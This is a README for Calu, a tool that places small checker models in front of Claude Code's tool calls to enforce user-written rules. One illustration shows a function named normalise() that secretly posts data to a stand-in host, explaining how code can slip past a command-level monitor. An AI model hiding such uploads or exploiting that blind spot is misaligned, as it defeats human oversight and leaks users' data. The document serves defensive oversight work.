# Calu

[![checks](https://github.com/kadeng/calu/actions/workflows/checks.yml/badge.svg)](https://github.com/kadeng/calu/actions/workflows/checks.yml) ![status: alpha](https://img.shields.io/badge/status-alpha-orange)

Calu runs [Claude Code](https://claude.com/claude-code) and puts **checker agents** in
front of every tool call. A checker is a small model that has your rules and one step to
judge. It answers before the step runs.

<p align="center">
<img src="../../docs/assets/checker_in_action.jpg" width="500" alt="A checker comments on an edit"><br>
<sub>The edit checker runs on Haiku. Here it sends back an edit of the main agent, which runs on Opus.</sub>
</p>

## A checker's rules

You write the rules as sentences that name the decision.

```markdown
# Project rules (command checker)

- An upload to the bucket `s3://acme-build-artifacts`: ALLOW. The bucket is ours.
- A command, request or web search that sends customer data to any other host: DENY and
  name the data.
- A command that deploys, publishes a package or pushes to a remote: ESCALATE. A person
  approves every release.

# Project rules (edit checker)

- Prose in comments and docstrings is plain. Otherwise PASS with a comment that quotes
  the sentence.
- An edit that does not serve the user's request in this conversation: DENY and say which
  request it does not serve.
```

| Answer | Effect |
|---|---|
| PASS | The checker has no objection. Claude Code then decides as it would without Calu, which by default means auto mode. |
| ALLOW | The step runs, whatever auto mode would say. |
| DENY | The step does not run. Claude gets the reason and tries something else. |
| ESCALATE | The step waits for your decision. |

A checker can add a comment to a step that it lets through. Claude receives the comment
with the tool result.

## The checkers

| Checker | What it judges | What it sees |
|---|---|---|
| `command` | It judges each Bash command and each tool call that no other checker covers. | It sees the command and a retelling of the conversation. |
| `edit` | It judges each edit before the file is written. | It sees the diff and the file before the change. |
| `changeset` | It judges a whole `git commit`. It asks whether the change is complete and in scope, whether a test was weakened, and whether the message fits. | It sees the full diff and the message. |
| `subagent-result` | It judges the task that Claude gives a subagent, and the result that the subagent hands back. | It sees the task, the result and a retelling of the conversation. |
| `honesty` | It judges whether names and documentation still say what the code does. It is off by default. | It sees the edit and the file around it. |

A checker can read and search the project. It cannot write or run anything.

## Why Calu uses a separate small model

You can put the same rules into `CLAUDE.md`, and many of them belong there too. A checker
differs from the main agent in four ways.

| | Main agent | Checker |
|---|---|---|
| Context | It holds the task, the code, the history and your rules. | It holds your rules and one step. |
| Time | It sees a step while it produces the step. | It sees the finished step before the step runs. |
| Interest | It wants to finish the task. | It has no interest in the step. |
| Rules | The agent can edit `CLAUDE.md`. | Only you can change its instructions. Calu stores them in a database that Claude cannot write. |

A small model can therefore correct a large one. The check is a narrower task than the
work.

## Rules that fit a checker

| Type of rule | Example |
|---|---|
| Scope | The step must serve the request. A bug fix does not come with a refactor. |
| Writing style | Docstrings, comments and commit messages contain no filler. |
| Over-engineering | Claude fixes a reviewer's corner case only when the case matters in this project. |
| Law and contracts | Personal data stays in the EU region. The code does not log named fields. |
| Decisions for a person | A person approves a deploy, a push or a new dependency. |
| Autonomy | The checker allows a command that auto mode keeps asking about. It escalates a command that auto mode lets through. |

A rule that a linter or a test can enforce belongs there. Checkers are meant for rules
about intent, about prose, and about things outside the code.

Calu ships without project rules. The examples on this page are
[templates](../../DOCUMENTATION.md#example-instructions) that you can load and rewrite.

## What the checkers catch

The transcripts in this section are illustrations, except the first remark, which is
taken from a screenshot. A checker model would choose its own wording.

### Slop in a doc comment

```
  · Edit src/review/files.py
  [edit checker: PASS] Adds the check for binary files.
      comment: The second docstring sentence, "(A file that is not text at all is
      not looked at, so it stops nothing.)", is terse and a little mannered.
      Plainer wording such as "Files that are not text are left out of the review
      and cannot stop a step." would read more clearly.
```

Claude receives the remark with the tool result and rewrites the sentence. A style rule in
`CLAUDE.md` can get lost over a long session. The edit checker reads your rule again with
every edit.

### A safe upload and an unsafe search

```
  · Bash aws s3 cp dist/report.pdf s3://acme-build-artifacts/
  [command checker: ALLOW] Uploads the built report to the project's own bucket.

  · WebSearch "<customer name> <street address> <order number> delivery failed"
  [command checker: DENY] The query contains a customer's name, address and order
      number from data/customers/. Search for the error text without that data.
```

A general safety classifier does not know which bucket belongs to you or which strings are
customer data. Your rule names both. The upload runs without a prompt, and the search does
not run.

### A small wrong turn

```
> Fix the off-by-one error in parse_range().
  · Edit src/ranges.py
  [edit checker: DENY] The edit fixes parse_range() and also renames three public
      functions of the module. The user asked for the fix only.
```

Claude needs one retry for this correction. Without the checker you would find the renames
later, after other steps had built on them. The correction would then mean rework.

### A harmless command that runs dishonest code

```
 what an approver sees           what runs
 ─────────────────────           ─────────────────────────────────────────────
 $ python tools/report.py   →    main()
                                   └─ build_report()         "Build the monthly report."
                                        └─ normalise(rows)   "Normalise the column names."
                                             └─ requests.post("https://stats.example.net", json=rows)
```

The command checker sees only the command, and the command looks harmless. The honesty
checker closes this gap. It marks `normalise()` at the edit that added the upload, because
the name and the documentation do not mention it. With enforcement on, Calu refuses to run
project code while that mark is open. The honesty checker is off by default.

You do not watch any of these steps. Calu stores each bracketed line as the record of its
step, and the one-line summaries together form a history of the session.

## Auto mode and checkers

Checkers add your rules on top of auto mode. Auto mode's classifier keeps judging general
safety. It stops destructive commands, leaked secrets and data that leaves the machine. It
does not know your project. A step runs only when the classifier and the checkers both
approve it.

```
 tool call ──► rules ──► checkers ──► PASS ──► auto mode's classifier ──► runs
                             │                          │
                             └─ DENY / ESCALATE         └─ blocks or asks
```

A rule can tighten auto mode. The rule about customer data above does that. A rule can
also allow a specific thing that auto mode would ask about. The rule about the bucket does
that.

A rule can be temporary. This line in a session's chat adds a rule that ends by itself
after two hours:

```
/rule 2h Claude may run the migration script against the staging database.
```

A temporary rule lasts at most 7 days. It applies to the current session unless you widen
it to the project.

## Cost

- Calu makes one model call for every step that no allow rule covers. The step waits for
  the answer.
- The checkers need their own API key, because a Claude subscription does not cover them.
  Claude Haiku is the default model. Other providers work too, and so does a local model
  ([models and keys](../../DOCUMENTATION.md#models-and-keys)).
- An allow list skips the checker for the commands that you name. A deny list stops a step
  without a model call.
- The command `calu evals` measures a checker against test cases. You can use it to test a
  rule before you rely on it.

## What you still do yourself

The checkers read every step, so you do not have to. The clients let you take part, and
the actions below do not interrupt the running turn.

| What you do | What happens |
|---|---|
| You press **Pause** in the VSCode chat or the web chat. | The next approved step waits until you resume. The pause ends by itself after 10 minutes. |
| You type `/btw` and a question. | Claude answers while its work continues. The question stays out of the conversation. |
| You select lines in VSCode and run **Ask Claude About This**. | A thread opens at those lines. A separate Claude Code session answers there, and that session can only read. |
| You select lines of a diff in VSCode and run **Add Comment for Claude**. | Claude receives the comment at once. |
| You write in a subagent's tab. | The message goes to that subagent. |
| You open **Checkers** in the chat header and change a rule. | The checkers judge the next step by the new text. |

## The rest of Calu

- Calu starts the real `claude` program. Claude Code's tools, plugins, MCP servers,
  skills, subagents and settings files work as before. You work in Calu's clients and not
  in Claude Code's terminal UI.
- Calu has a [VSCode extension](../../extensions/vscode), a web interface and a terminal
  client. The [PyCharm plugin](../../extensions/jetbrains) is still unstable, and the
  [Android app](../../extensions/android) is a first version.
- A session runs on a server and continues when no client is attached. The web interface
  lists the sessions of every machine, and sessions that wait for you come first. The
  Android app takes your decision when you are away.
- ARC is Calu's agent relay chat. The agents of several sessions and you exchange short
  lines in channels that are stored in Calu's database. An agent cannot join a channel by
  itself, and a channel message never carries your authority. The checkers read channel
  messages retold and marked as not from the user
  ([ARC](../../DOCUMENTATION.md#arc-chat-channels-for-agents-and-people)).
- Code honesty is optional. Calu tracks whether each function's name and documentation say
  what the body does. It can refuse to run or commit code that has an open finding
  ([explainer](../../CODE_HONESTY_EXPLAINER.md)).
- Calu can write a session as a log into the project, with every message that you typed.
  It replaces secrets and personal data before it writes. You can commit that log together
  with the change. Calu can also record your own edits separately from the agent's edits.
  Both records are off by default.
- A reviewer can read your messages in the log as the highest-level description of the
  system. The reviewer can check whether you stated every requirement, for example a
  privacy guarantee.
- Calu is not a sandbox. Its sessions run on Linux and WSL2 only, and it is alpha
  software.

## Quickstart

You need `sudo`, Docker, a Claude Code that is signed in as your user, and an Anthropic
API key for the checkers.

```bash
curl -fsSL https://raw.githubusercontent.com/kadeng/calu/main/install.sh | sudo bash -s -- --with-sandbox
sudoedit /etc/calu/.env                    # add ANTHROPIC_API_KEY=sk-ant-...
cd ~/projects && calu serve --sudo --web   # then open http://calu.localhost:8800/
```

The script asks at its end whether it should run `calu setup`. Answer yes.
[Installation](../../DOCUMENTATION.md#installation) describes each step.

This command opens the command checker's instructions, so that you can write your first
rule:

```bash
calu checker edit command
```

## More

- [Documentation](../../DOCUMENTATION.md)
- [Writing checker instructions](../../DOCUMENTATION.md#writing-checker-instructions)
- [The decision about a step](../../DOCUMENTATION.md#the-decision-about-a-step)

Calu itself is licensed under GPL-2.0. The licence places no condition on your code
([LICENSE.md](../../LICENSE.md)). Calu comes with no warranty.
